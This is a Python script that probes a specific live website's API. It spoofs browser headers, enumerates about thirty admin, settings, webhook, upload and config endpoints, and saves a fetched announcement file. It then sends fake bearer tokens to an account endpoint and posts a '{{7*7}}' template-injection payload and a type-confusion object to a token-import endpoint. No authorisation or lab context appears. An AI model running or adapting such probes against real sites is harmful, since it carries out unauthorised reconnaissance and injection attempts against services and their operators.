import json, time, urllib.request, urllib.error
BASE='https://g.hotkey.top'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
def call(path, data=None, method=None, extra=None, to=20):
    h={'Origin':BASE,'Referer':BASE+'/','User-Agent':UA,'Accept':'application/json, text/plain, */*'}
    if data is not None: h['Content-Type']='application/json'
    if extra: h.update(extra)
    body=json.dumps(data).encode() if data is not None else None
    req=urllib.request.Request(BASE+path, data=body, headers=h, method=method or ('POST' if data is not None else 'GET'))
    try:
        r=urllib.request.urlopen(req, timeout=to); return r.status, r.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code, e.read().decode('utf-8','replace')
    except Exception as e: return -1, 'ERR '+repr(e)[:200]
def show(tag,r):
    st,b=r; print('%-48s -> %s len=%d | %s'%(tag,st,len(b),b[:300].replace('\n',' ')),flush=True)
t0=time.time()
P=['/api/templates','/api/notification-templates','/api/alert-templates','/api/message-templates',
   '/api/notify-templates','/api/template','/api/settings/notifications','/api/settings/usage-sync-alert',
   '/api/settings/vk-settlement-push','/api/docs','/api/openapi.json','/api/health','/api/version',
   '/api/config','/api/public/config','/api/auth/google/config','/api/login/config','/api/signup',
   '/api/register','/api/public/announcements','/api/announcement','/api/announcement/4',
   '/api/webhook-settings/test','/api/turnstile-settings','/api/upload-settings','/api/bgg-admin-settings',
   '/api/domains','/api/managers','/api/principals','/api/suppliers','/api/share','/api/portal/config']
for p in P:
    show('GET '+p, call(p)); time.sleep(0.5)
st,b=call('/api/announcement/latest')
open('ann_latest.json','w').write(b)
print('announcement latest len', len(b))
# what does the announcement content look like around braces
import re
print('braces:', re.findall(r'\{[^{}]{0,40}\}', b)[:20])
# token/deser probes with fake bearer to observe parsing order
for tok in ['vks_test','yks_test','vks_','Bearer','null']:
    show('GET /api/me Bearer '+tok, call('/api/me', extra={'Authorization':'Bearer '+tok})); time.sleep(0.4)
show('POST import with fake vks_', call('/api/accounts/import-tokens', {'text':'{{7*7}}'}, extra={'Authorization':'Bearer vks_test'}))
show('POST import with fake vks_ obj', call('/api/accounts/import-tokens', {'text':{'a':1}}, extra={'Authorization':'Bearer vks_test'}))
print('DONE %.1fs'%(time.time()-t0))
